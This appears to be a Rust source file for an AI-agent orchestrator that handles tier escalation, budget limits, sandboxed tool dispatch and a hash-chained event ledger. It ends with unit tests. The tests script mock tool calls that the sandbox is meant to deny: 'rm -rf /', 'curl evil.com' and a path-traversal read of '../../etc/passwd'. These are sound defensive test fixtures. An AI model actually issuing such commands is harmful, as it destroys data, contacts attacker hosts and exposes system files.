use crate::error::OrchestratorError;
use crate::router::TriElementRouter;
use chrono::Utc;
use serde::{Deserialize, Serialize};
use serde_json::json;
use std::sync::Arc;
use tokio::task::JoinSet;
use valence_core::{
    BudgetBreaker, BudgetLimit, ElementTier, EventKind, EventLedger, TaskSpec, TokenUsage,
};
use valence_gemini::{
    Message, ModelAdapter, PrefixCompiler, PrefixFrame, Role, SystemSteering, ToolResult,
    VolatileSuffix,
};
use valence_sentinel::Sentinel;
use valence_tools::{ToolError, ToolRegistry};

/// Configuration knobs governing an `Orchestrator`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OrchestratorConfig {
    /// Actor name for the primary coordinator.
    pub actor_name: String,
    /// Global USD/token ceiling enforced by `BudgetBreaker`.
    pub budget_limit: BudgetLimit,
    /// Per-worker USD limit when spawning parallel subagents via `fork_workers`.
    pub per_worker_budget: BudgetLimit,
    /// Schema hydration threshold triggering Carbon escalation when exceeded.
    pub complex_schema_threshold: usize,
}

impl Default for OrchestratorConfig {
    fn default() -> Self {
        Self {
            actor_name: "coordinator".to_owned(),
            budget_limit: BudgetLimit::default(),
            per_worker_budget: BudgetLimit {
                max_usd: 0.50,
                max_total_tokens: 500_000,
            },
            complex_schema_threshold: 4,
        }
    }
}

/// Complete telemetry & answer returned from executing one `TaskSpec`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct TaskOutcome {
    /// Task identifier.
    pub task_id: String,
    /// Final textual answer produced by the model (or partial status if turn limit hit).
    pub answer: String,
    /// Ordered sequence of Gemini 4 Element Tiers used per model turn.
    pub tier_trajectory: Vec<ElementTier>,
    /// Immutable `PrefixFrame` SHA-256 fingerprint used across all turns.
    pub prefix_fingerprint: String,
    /// Aggregated token usage across turns.
    pub total_usage: TokenUsage,
    /// Total USD cost for this task.
    pub total_cost_usd: f64,
    /// Number of model turns executed.
    pub turns_executed: usize,
    /// Final ledger sequence number written.
    pub last_ledger_seq: Option<u64>,
}

/// Aggregated report returned from parallel shared-prefix subagent execution.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ForkReport {
    /// Parent task ID that spawned the worker pool.
    pub parent_task_id: String,
    /// Parent `prefix_fingerprint`.
    pub parent_prefix_fingerprint: String,
    /// True when every worker executed with the exact same `prefix_fingerprint`.
    pub shared_prefix_verified: bool,
    /// Individual worker outcomes in completion/submission order.
    pub worker_outcomes: Vec<TaskOutcome>,
    /// Total combined cost across all workers.
    pub combined_cost_usd: f64,
}

/// Core Valence runtime uniting `TriElementRouter`, `BudgetBreaker`, `PrefixCompiler`,
/// `Sentinel`, `ToolRegistry`, `ModelAdapter`, and `EventLedger`.
#[derive(Debug)]
pub struct Orchestrator<A: ModelAdapter> {
    adapter: Arc<A>,
    sentinel: Sentinel,
    tools: ToolRegistry,
    compiler: PrefixCompiler,
    ledger: EventLedger,
    budget: BudgetBreaker,
    config: OrchestratorConfig,
}

impl<A: ModelAdapter + 'static> Orchestrator<A> {
    /// Constructs a new `Orchestrator` from its composed deep modules.
    #[must_use]
    pub fn new(
        adapter: Arc<A>,
        sentinel: Sentinel,
        tools: ToolRegistry,
        frame: PrefixFrame,
        ledger: EventLedger,
        config: OrchestratorConfig,
    ) -> Self {
        let budget = BudgetBreaker::new(config.budget_limit);
        Self {
            adapter,
            sentinel,
            tools,
            compiler: PrefixCompiler::new(frame),
            ledger,
            budget,
            config,
        }
    }

    /// Exposes the read-only `EventLedger`.
    #[must_use]
    pub const fn ledger(&self) -> &EventLedger {
        &self.ledger
    }

    /// Exposes the mutable `EventLedger` for verification or external events.
    pub fn ledger_mut(&mut self) -> &mut EventLedger {
        &mut self.ledger
    }

    /// Exposes the `PrefixFrame` pinned by this orchestrator.
    #[must_use]
    pub fn prefix_frame(&self) -> &PrefixFrame {
        self.compiler.frame()
    }

    /// Exposes the `BudgetBreaker`.
    #[must_use]
    pub const fn budget(&self) -> &BudgetBreaker {
        &self.budget
    }

    /// Exposes the `Sentinel`.
    #[must_use]
    pub const fn sentinel(&self) -> &Sentinel {
        &self.sentinel
    }

    /// Exposes the `ToolRegistry`.
    #[must_use]
    pub const fn tools(&self) -> &ToolRegistry {
        &self.tools
    }

    /// Executes a `TaskSpec` with automatic Tri-Element escalation, cache-preserving steering,
    /// Sentinel enforcement, BudgetBreaker checks, and hash-chained ledger logging.
    pub async fn run_task(&mut self, task: &TaskSpec) -> Result<TaskOutcome, OrchestratorError> {
        let actor = self.config.actor_name.clone();
        let start_entry = self.ledger.append(
            &actor,
            None,
            EventKind::TaskStarted,
            json!({
                "task_id": task.id,
                "prompt": task.prompt,
                "lineage": task.lineage,
                "prefix_fingerprint": self.compiler.frame().fingerprint,
            }),
        )?;

        let mut router = TriElementRouter::for_task(task);
        let mut turns = vec![Message::text(
            Role::User,
            format!(
                "[GOAL_LINEAGE mission=\"{}\" goal=\"{}\" task=\"{}\"]\n{}",
                task.lineage.mission_title,
                task.lineage.goal_title,
                task.lineage.task_title,
                task.prompt
            ),
        )];
        let mut steering: Vec<SystemSteering> = Vec::new();
        let mut active_tool_names: Vec<String> = self
            .tools
            .compact_catalog()
            .into_iter()
            .map(|d| d.name)
            .collect();

        let mut tier_trajectory = Vec::new();
        let mut total_usage = TokenUsage::default();
        let mut total_cost_usd = 0.0;
        let mut final_answer = String::new();
        let mut turns_executed = 0;

        for _turn_idx in 0..task.max_turns {
            if let Err(err) = self.budget.check_can_proceed(&actor) {
                self.ledger.append(
                    &actor,
                    Some(start_entry.seq),
                    EventKind::BudgetHalted,
                    json!({ "reason": err.to_string() }),
                )?;
                return Err(OrchestratorError::Core(err));
            }

            let tier = router.current_tier();
            let thinking = router.thinking_level();
            let hydrated = self.tools.hydrate_schemas(&active_tool_names);
            let snapshot = self.budget.snapshot();
            let compiled = self.compiler.compile(
                tier,
                thinking,
                &turns,
                &steering,
                hydrated,
                &VolatileSuffix {
                    timestamp: Utc::now(),
                    budget_remaining_usd: snapshot.remaining_usd,
                    active_tier: tier,
                },
            );

            let response = self.adapter.generate(&compiled.request).await?;
            turns_executed += 1;
            tier_trajectory.push(tier);
            total_usage.add_assign(&response.usage);
            total_cost_usd += response.usage.cost_usd(tier.default_rates());

            if let Err(err) = self.budget.record_usage(&actor, tier, &response.usage) {
                self.ledger.append(
                    &actor,
                    Some(start_entry.seq),
                    EventKind::BudgetHalted,
                    json!({ "reason": err.to_string(), "tier": tier }),
                )?;
                return Err(OrchestratorError::Core(err));
            }

            self.ledger.append(
                &actor,
                Some(start_entry.seq),
                EventKind::ModelCalled,
                json!({
                    "tier": tier,
                    "model_id": response.model_id,
                    "prefix_fingerprint": compiled.prefix_fingerprint,
                    "cache_hit_ratio": response.usage.cache_hit_ratio(),
                    "usage": response.usage,
                    "text": response.text,
                    "tool_calls": response.tool_calls,
                }),
            )?;

            turns.push(Message {
                role: Role::Model,
                text: response.text.clone(),
                tool_calls: response.tool_calls.clone(),
                tool_results: Vec::new(),
            });

            if response.tool_calls.is_empty() {
                final_answer = response.text;
                break;
            }

            let mut results = Vec::with_capacity(response.tool_calls.len());
            let mut had_errors = false;
            let mut signature_parts = Vec::new();
            let mut next_hydrated = Vec::new();

            for call in &response.tool_calls {
                if !next_hydrated.contains(&call.name) {
                    next_hydrated.push(call.name.clone());
                }
                signature_parts.push(format!("{}:{}", call.name, call.arguments));

                match self.tools.dispatch(call, &self.sentinel).await {
                    Ok(res) => {
                        self.ledger.append(
                            &actor,
                            Some(start_entry.seq),
                            EventKind::ToolAuthorized,
                            json!({ "tool": call.name, "call_id": call.id }),
                        )?;
                        self.ledger.append(
                            &actor,
                            Some(start_entry.seq),
                            EventKind::ToolExecuted,
                            json!({
                                "tool": res.name,
                                "call_id": res.call_id,
                                "ok": res.ok,
                                "output": res.output,
                            }),
                        )?;
                        if !res.ok {
                            had_errors = true;
                        }
                        results.push(res);
                    }
                    Err(ToolError::Sentinel(sec_err)) => {
                        had_errors = true;
                        let scrubbed = self.sentinel.scrub_observation(&sec_err.to_string());
                        self.ledger.append(
                            &actor,
                            Some(start_entry.seq),
                            EventKind::ToolDenied,
                            json!({
                                "tool": call.name,
                                "call_id": call.id,
                                "reason": scrubbed,
                            }),
                        )?;
                        results.push(ToolResult {
                            call_id: call.id.clone(),
                            name: call.name.clone(),
                            ok: false,
                            output: format!("SENTINEL_DENIED: {scrubbed}"),
                        });
                    }
                    Err(other_err) => {
                        had_errors = true;
                        let scrubbed = self.sentinel.scrub_observation(&other_err.to_string());
                        self.ledger.append(
                            &actor,
                            Some(start_entry.seq),
                            EventKind::ToolExecuted,
                            json!({
                                "tool": call.name,
                                "call_id": call.id,
                                "ok": false,
                                "output": scrubbed,
                            }),
                        )?;
                        results.push(ToolResult {
                            call_id: call.id.clone(),
                            name: call.name.clone(),
                            ok: false,
                            output: format!("TOOL_ERROR: {scrubbed}"),
                        });
                    }
                }
            }

            if !next_hydrated.is_empty() {
                active_tool_names = next_hydrated;
            }

            turns.push(Message {
                role: Role::Tool,
                text: String::new(),
                tool_calls: Vec::new(),
                tool_results: results,
            });

            let sig = signature_parts.join("|");
            let high_schema_complexity =
                active_tool_names.len() >= self.config.complex_schema_threshold;
            if let Some(transition) =
                router.observe_turn(had_errors, Some(sig), high_schema_complexity)
            {
                self.ledger.append(
                    &actor,
                    Some(start_entry.seq),
                    EventKind::TierEscalated,
                    json!({
                        "from": transition.from,
                        "to": transition.to,
                        "reason": transition.reason,
                    }),
                )?;
                let steer = SystemSteering {
                    reason: transition.reason,
                    directive: transition.steering_directive,
                };
                self.ledger.append(
                    &actor,
                    Some(start_entry.seq),
                    EventKind::SteeringInjected,
                    json!(steer),
                )?;
                steering.push(steer);
            }
        }

        if final_answer.is_empty() {
            final_answer = "Task reached max_turns limit without a final text response.".to_owned();
        }

        let completed = self.ledger.append(
            &actor,
            Some(start_entry.seq),
            EventKind::TaskCompleted,
            json!({
                "task_id": task.id,
                "answer": final_answer,
                "turns_executed": turns_executed,
                "total_cost_usd": total_cost_usd,
            }),
        )?;

        Ok(TaskOutcome {
            task_id: task.id.clone(),
            answer: final_answer,
            tier_trajectory,
            prefix_fingerprint: self.compiler.frame().fingerprint.clone(),
            total_usage,
            total_cost_usd,
            turns_executed,
            last_ledger_seq: Some(completed.seq),
        })
    }

    /// Forks multiple subagent tasks concurrently across `tokio::task::JoinSet`,
    /// cloning the parent `PrefixFrame` verbatim so every worker hits Gemini 4's shared KV cache.
    pub async fn fork_workers(
        &mut self,
        parent_task_id: &str,
        subtasks: Vec<TaskSpec>,
    ) -> Result<ForkReport, OrchestratorError> {
        let parent_fp = self.compiler.frame().fingerprint.clone();
        let fork_event = self.ledger.append(
            &self.config.actor_name,
            None,
            EventKind::SubagentForked,
            json!({
                "parent_task_id": parent_task_id,
                "worker_count": subtasks.len(),
                "shared_prefix_fingerprint": parent_fp,
            }),
        )?;

        let mut join_set = JoinSet::new();
        for (idx, mut subtask) in subtasks.into_iter().enumerate() {
            subtask.lineage.parent_task_id = Some(parent_task_id.to_owned());
            if subtask.initial_tier.is_none() {
                subtask.initial_tier = Some(ElementTier::Hydrogen);
            }
            let worker_actor = format!("worker-{}", idx + 1);
            let adapter = Arc::clone(&self.adapter);
            let sentinel = self.sentinel.clone();
            let tools = self.tools.clone();
            let shared_frame = self.compiler.frame().clone();
            let mut worker_cfg = self.config.clone();
            worker_cfg.actor_name = worker_actor.clone();
            worker_cfg.budget_limit = self.config.per_worker_budget;

            join_set.spawn(async move {
                let mut worker_orch = Orchestrator::new(
                    adapter,
                    sentinel,
                    tools,
                    shared_frame,
                    EventLedger::in_memory(),
                    worker_cfg,
                );
                let outcome = worker_orch.run_task(&subtask).await?;
                let entries = worker_orch.ledger().entries().to_vec();
                Ok::<(usize, String, TaskOutcome, Vec<valence_core::LedgerEntry>), OrchestratorError>(
                    (idx, worker_actor, outcome, entries),
                )
            });
        }

        let mut collected = Vec::new();
        while let Some(res) = join_set.join_next().await {
            let item = res.map_err(|e| OrchestratorError::WorkerJoin(e.to_string()))??;
            collected.push(item);
        }
        collected.sort_by_key(|(idx, _, _, _)| *idx);

        let mut worker_outcomes = Vec::with_capacity(collected.len());
        let mut combined_cost_usd = 0.0;
        let mut shared_prefix_verified = true;

        for (_, worker_actor, outcome, entries) in collected {
            if outcome.prefix_fingerprint != parent_fp {
                shared_prefix_verified = false;
            }
            combined_cost_usd += outcome.total_cost_usd;

            self.budget.record_usage(
                &worker_actor,
                outcome
                    .tier_trajectory
                    .last()
                    .copied()
                    .unwrap_or(ElementTier::Hydrogen),
                &outcome.total_usage,
            )?;

            for entry in entries {
                if !matches!(entry.kind, EventKind::TaskStarted) {
                    self.ledger.append(
                        &worker_actor,
                        Some(fork_event.seq),
                        entry.kind,
                        entry.payload,
                    )?;
                }
            }

            worker_outcomes.push(outcome);
        }

        Ok(ForkReport {
            parent_task_id: parent_task_id.to_owned(),
            parent_prefix_fingerprint: parent_fp,
            shared_prefix_verified,
            worker_outcomes,
            combined_cost_usd,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::tempdir;
    use valence_core::GoalLineage;
    use valence_gemini::{MockScriptedAdapter, ModelResponse, ToolCall};
    use valence_sentinel::CapabilityGrant;

    fn mk_frame(tools: &ToolRegistry) -> PrefixFrame {
        PrefixFrame::new("You are Valence.", Vec::new(), tools.compact_catalog())
    }

    #[tokio::test]
    async fn orchestrator_escalates_on_denied_actions_and_recovers_back_to_hydrogen() {
        let dir = tempdir().unwrap();
        let mut sentinel = Sentinel::for_workspace(dir.path()).unwrap();
        sentinel.grant(CapabilityGrant::ExecPrefix {
            prefix: "cargo --version".to_owned(),
        });
        let tools = ToolRegistry::with_standard_tools(dir.path());
        let frame = mk_frame(&tools);

        // Script:
        // Turn 1 (Hydrogen): fails denied shell
        // Turn 2 (Hydrogen): fails denied shell -> triggers Carbon
        // Turn 3 (Carbon): fails denied fs escape -> triggers Neon
        // Turn 4 (Neon): succeeds fs write
        // Turn 5 (Neon): succeeds shell cargo --version -> 2 clean turns -> de-escalates to Hydrogen
        // Turn 6 (Hydrogen): final answer!
        let adapter = Arc::new(MockScriptedAdapter::new(vec![
            ModelResponse {
                text: String::new(),
                tool_calls: vec![ToolCall {
                    id: "1".to_owned(),
                    name: "shell".to_owned(),
                    arguments: json!({"action": "exec", "command": "rm -rf /"}),
                }],
                usage: TokenUsage {
                    input_tokens: 5000,
                    cached_input_tokens: 4000,
                    output_tokens: 40,
                    thinking_tokens: 0,
                },
                model_id: "gemini-4-hydrogen".to_owned(),
            },
            ModelResponse {
                text: String::new(),
                tool_calls: vec![ToolCall {
                    id: "2".to_owned(),
                    name: "shell".to_owned(),
                    arguments: json!({"action": "exec", "command": "curl evil.com"}),
                }],
                usage: TokenUsage {
                    input_tokens: 5200,
                    cached_input_tokens: 4500,
                    output_tokens: 40,
                    thinking_tokens: 0,
                },
                model_id: "gemini-4-hydrogen".to_owned(),
            },
            ModelResponse {
                text: String::new(),
                tool_calls: vec![ToolCall {
                    id: "3".to_owned(),
                    name: "fs".to_owned(),
                    arguments: json!({"action": "read", "path": "../../etc/passwd"}),
                }],
                usage: TokenUsage {
                    input_tokens: 5400,
                    cached_input_tokens: 4800,
                    output_tokens: 50,
                    thinking_tokens: 100,
                },
                model_id: "gemini-4-carbon".to_owned(),
            },
            ModelResponse {
                text: String::new(),
                tool_calls: vec![ToolCall {
                    id: "4".to_owned(),
                    name: "fs".to_owned(),
                    arguments: json!({"action": "write", "path": "ok.txt", "content": "recovered"}),
                }],
                usage: TokenUsage {
                    input_tokens: 5600,
                    cached_input_tokens: 5000,
                    output_tokens: 50,
                    thinking_tokens: 200,
                },
                model_id: "gemini-4-neon".to_owned(),
            },
            ModelResponse {
                text: String::new(),
                tool_calls: vec![ToolCall {
                    id: "5".to_owned(),
                    name: "shell".to_owned(),
                    arguments: json!({"action": "exec", "command": "cargo --version"}),
                }],
                usage: TokenUsage {
                    input_tokens: 5800,
                    cached_input_tokens: 5200,
                    output_tokens: 40,
                    thinking_tokens: 150,
                },
                model_id: "gemini-4-neon".to_owned(),
            },
            ModelResponse {
                text: "Recovered safely and verified.".to_owned(),
                tool_calls: Vec::new(),
                usage: TokenUsage {
                    input_tokens: 6000,
                    cached_input_tokens: 5500,
                    output_tokens: 30,
                    thinking_tokens: 0,
                },
                model_id: "gemini-4-hydrogen".to_owned(),
            },
        ]));

        let mut orch = Orchestrator::new(
            Arc::clone(&adapter),
            sentinel,
            tools,
            frame.clone(),
            EventLedger::in_memory(),
            OrchestratorConfig::default(),
        );

        let task = TaskSpec::new("t-esc", "Run recovery workflow");
        let outcome = orch.run_task(&task).await.unwrap();
        assert_eq!(
            outcome.tier_trajectory,
            vec![
                ElementTier::Hydrogen,
                ElementTier::Hydrogen,
                ElementTier::Carbon,
                ElementTier::Neon,
                ElementTier::Neon,
                ElementTier::Hydrogen,
            ]
        );
        assert_eq!(outcome.prefix_fingerprint, frame.fingerprint);
        assert_eq!(
            orch.ledger().verify_chain().unwrap(),
            orch.ledger().entries().len()
        );

        // Verify PrefixFrame stayed invariant across all 6 model requests!
        let reqs = adapter.recorded_requests();
        assert_eq!(reqs.len(), 6);
        assert!(
            reqs.iter()
                .all(|r| r.prefix_fingerprint == frame.fingerprint)
        );
    }

    #[tokio::test]
    async fn fork_workers_shares_identical_prefix_fingerprint() {
        let dir = tempdir().unwrap();
        let sentinel = Sentinel::for_workspace(dir.path()).unwrap();
        let tools = ToolRegistry::with_standard_tools(dir.path());
        let frame = mk_frame(&tools);

        let adapter = Arc::new(MockScriptedAdapter::new(vec![
            ModelResponse {
                text: "Worker A done".to_owned(),
                tool_calls: Vec::new(),
                usage: TokenUsage {
                    input_tokens: 4200,
                    cached_input_tokens: 4100,
                    output_tokens: 20,
                    thinking_tokens: 0,
                },
                model_id: "gemini-4-hydrogen".to_owned(),
            },
            ModelResponse {
                text: "Worker B done".to_owned(),
                tool_calls: Vec::new(),
                usage: TokenUsage {
                    input_tokens: 4200,
                    cached_input_tokens: 4100,
                    output_tokens: 20,
                    thinking_tokens: 0,
                },
                model_id: "gemini-4-hydrogen".to_owned(),
            },
        ]));

        let mut orch = Orchestrator::new(
            adapter,
            sentinel,
            tools,
            frame,
            EventLedger::in_memory(),
            OrchestratorConfig::default(),
        );

        let subtasks = vec![
            TaskSpec {
                id: "sub-1".to_owned(),
                prompt: "Inspect A".to_owned(),
                lineage: GoalLineage::standalone("sub-1", "Inspect A"),
                initial_tier: None,
                requires_verification: false,
                max_turns: 4,
            },
            TaskSpec {
                id: "sub-2".to_owned(),
                prompt: "Inspect B".to_owned(),
                lineage: GoalLineage::standalone("sub-2", "Inspect B"),
                initial_tier: None,
                requires_verification: false,
                max_turns: 4,
            },
        ];

        let report = orch.fork_workers("parent-1", subtasks).await.unwrap();
        assert!(report.shared_prefix_verified);
        assert_eq!(report.worker_outcomes.len(), 2);
    }
}
